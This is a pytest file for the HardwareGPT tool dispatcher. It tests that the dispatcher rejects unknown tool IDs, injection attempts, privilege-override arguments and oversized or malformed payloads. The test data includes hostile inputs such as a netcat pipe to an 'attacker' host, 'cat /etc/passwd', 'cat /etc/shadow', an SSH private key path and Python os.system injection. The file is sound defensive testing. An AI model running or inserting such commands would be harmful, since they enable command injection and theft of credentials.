"""Phase 3 tests for strict tool registry, deterministic dispatcher, and CLI catalog."""

from __future__ import annotations

import json
import subprocess
from dataclasses import dataclass

import pytest

from hardwaregpt.cli import main
from hardwaregpt.models import CommandResult
from hardwaregpt.security.audit_log import SecurityAuditLogger
from hardwaregpt.security.command_runner import CommandRunner, CommandTimeoutError
from hardwaregpt.security.path_reader import ApprovedPathReader
from hardwaregpt.security.privilege import PrivilegePolicy
from hardwaregpt.tools.dispatcher import MAX_DISPATCH_PAYLOAD_BYTES, ToolDispatcher
from hardwaregpt.tools.registry import TOOL_REGISTRY, get_tool_catalog


def test_tool_registry_is_immutable_and_contains_all_expected_tools() -> None:
    expected = {
        "get_environment_info",
        "get_cpu_info",
        "get_memory_info",
        "get_memory_hardware_info",
        "get_storage_info",
        "get_gpu_info",
        "get_motherboard_info",
        "get_bios_info",
        "get_hardware_snapshot",
    }
    assert set(TOOL_REGISTRY.keys()) == expected

    with pytest.raises(TypeError):
        TOOL_REGISTRY["evil_tool"] = TOOL_REGISTRY["get_cpu_info"]  # type: ignore[index]

    dispatcher = ToolDispatcher()
    with pytest.raises(TypeError):
        dispatcher._handlers["evil_tool"] = lambda *_: None  # type: ignore[index]


@pytest.mark.parametrize(
    "malicious_tool_id",
    [
        "",
        "unknown_tool",
        "get_cpu_info; id",
        "get_gpu_info && cat /etc/passwd",
        "get_cpu_info | nc attacker 4444",
        "$(whoami)",
        "`id`",
        "/usr/bin/uname",
        "../security/command_runner",
        "__import__('os').system('id')",
    ],
)
def test_dispatcher_rejects_unknown_and_injection_tool_ids(malicious_tool_id: str) -> None:
    dispatcher = ToolDispatcher()
    resp = dispatcher.dispatch(malicious_tool_id, {})

    assert resp.ok is False
    assert resp.status == "rejected"
    assert resp.error is not None
    assert resp.error.code == "UnknownTool"
    assert resp.tool_id == "<unregistered_tool>"
    assert dispatcher.audit_logger.events[-1].tool_id == "<unregistered_tool>"


@pytest.mark.parametrize(
    "bad_args",
    [
        {"sudo": True},
        {"elevate": True},
        {"shell": True},
        {"executable": "/bin/sh"},
        {"command": "cat /etc/shadow"},
        {"path": "/home/dell/.ssh/id_rsa"},
        {"timeout_seconds": 999},
        {"unexpected_field": "hello"},
    ],
)
def test_dispatcher_rejects_policy_overrides_and_unexpected_arguments(
    bad_args: dict[str, object],
) -> None:
    dispatcher = ToolDispatcher()
    resp = dispatcher.dispatch("get_cpu_info", bad_args)

    assert resp.ok is False
    assert resp.status == "rejected"
    assert resp.error is not None
    assert resp.error.code in ("SecurityPolicyViolation", "ValidationError")


def test_dispatcher_rejects_invalid_types_malformed_json_and_oversized_payloads() -> None:
    dispatcher = ToolDispatcher()

    # Strict type rejection: include_limitations must be bool, not str.
    bad_type = dispatcher.dispatch("get_hardware_snapshot", {"include_limitations": "true"})
    assert bad_type.ok is False
    assert bad_type.status == "rejected"
    assert bad_type.error is not None
    assert bad_type.error.code == "ValidationError"

    # Malformed JSON.
    bad_json = dispatcher.dispatch_json("{not valid json")
    assert bad_json.ok is False
    assert bad_json.error is not None
    assert bad_json.error.code == "MalformedJSON"

    # Non-object JSON root.
    non_obj = dispatcher.dispatch_json('["get_cpu_info"]')
    assert non_obj.ok is False
    assert non_obj.error is not None
    assert non_obj.error.code == "InvalidRequestType"

    # Non-UTF-8 bytes.
    bad_utf8 = dispatcher.dispatch_json(b"\xff\xfe\xfd")
    assert bad_utf8.ok is False
    assert bad_utf8.error is not None
    assert bad_utf8.error.code == "MalformedRequest"

    # Oversized raw JSON payload.
    oversized = json.dumps({"tool_id": "get_cpu_info", "arguments": {"x": "A" * MAX_DISPATCH_PAYLOAD_BYTES}})
    resp_big = dispatcher.dispatch_json(oversized)
    assert resp_big.ok is False
    assert resp_big.error is not None
    assert resp_big.error.code == "PayloadTooLarge"

    # Deeply nested payload.
    nested = {"a": {"b": {"c": {"d": {"e": 1}}}}}
    resp_deep = dispatcher.dispatch("get_cpu_info", nested)
    assert resp_deep.ok is False
    assert resp_deep.error is not None
    assert resp_deep.error.code == "PayloadTooLarge"


def test_dispatcher_rejects_root_privilege_context(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("os.geteuid", lambda: 0)
    dispatcher = ToolDispatcher(privilege_policy=PrivilegePolicy(reject_root_process=True))
    resp = dispatcher.dispatch("get_environment_info", {})

    assert resp.ok is False
    assert resp.status == "permission_denied"
    assert resp.error is not None
    assert resp.error.code == "PrivilegeViolation"
    assert dispatcher.audit_logger.events[-1].status == "permission_denied"


def test_dispatcher_handles_malformed_or_timed_out_subprocess_safely() -> None:
    @dataclass
    class _StubRunner:
        def is_available(self, _cid: str) -> bool:
            return True

        def run(self, cid: str, **_kwargs: object) -> CommandResult:
            if cid == "lscpu_json":
                raise CommandTimeoutError("timed out")
            return CommandResult(
                command_id=cid,
                executable="/usr/bin/uname",
                args=(),
                returncode=0,
                stdout="Linux host 6.8 x86_64 GNU/Linux",
                stderr="",
                duration_ms=1.0,
            )

    dispatcher = ToolDispatcher(
        runner=_StubRunner(),  # type: ignore[arg-type]
        path_reader=ApprovedPathReader(),
        audit_logger=SecurityAuditLogger(approved_tool_ids=frozenset(TOOL_REGISTRY.keys())),
    )
    resp = dispatcher.dispatch("get_environment_info", {})

    assert resp.ok is False
    assert resp.status == "error"
    assert resp.error is not None
    assert resp.error.code == "CommandTimeoutError"


def test_dispatcher_live_wsl2_execution_and_no_sensitive_leakage() -> None:
    dispatcher = ToolDispatcher()

    for tool_id in ("get_environment_info", "get_cpu_info", "get_gpu_info", "get_bios_info"):
        resp = dispatcher.dispatch_json(json.dumps({"tool_id": tool_id, "arguments": {}}))
        assert resp.ok is True
        assert resp.status == "success"
        assert resp.data is not None
        serialized = resp.model_dump_json().lower()
        assert '"serial"' not in serialized
        assert '"uuid"' not in serialized

    assert len(dispatcher.audit_logger.events) == 4


def test_cli_list_tools_text_and_json_smoke(capsys) -> None:
    catalog = get_tool_catalog(runner=CommandRunner(verify_executables=False))
    assert len(catalog) == 9

    rc_text = main(["--list-tools"])
    out_text = capsys.readouterr().out
    assert rc_text == 0
    assert "HardwareGPT - Registered Tools (Phase 3)" in out_text
    assert "get_hardware_snapshot" in out_text

    rc_json = main(["--list-tools", "--json"])
    out_json = capsys.readouterr().out
    assert rc_json == 0
    parsed = json.loads(out_json)
    assert isinstance(parsed, list)
    assert len(parsed) == 9
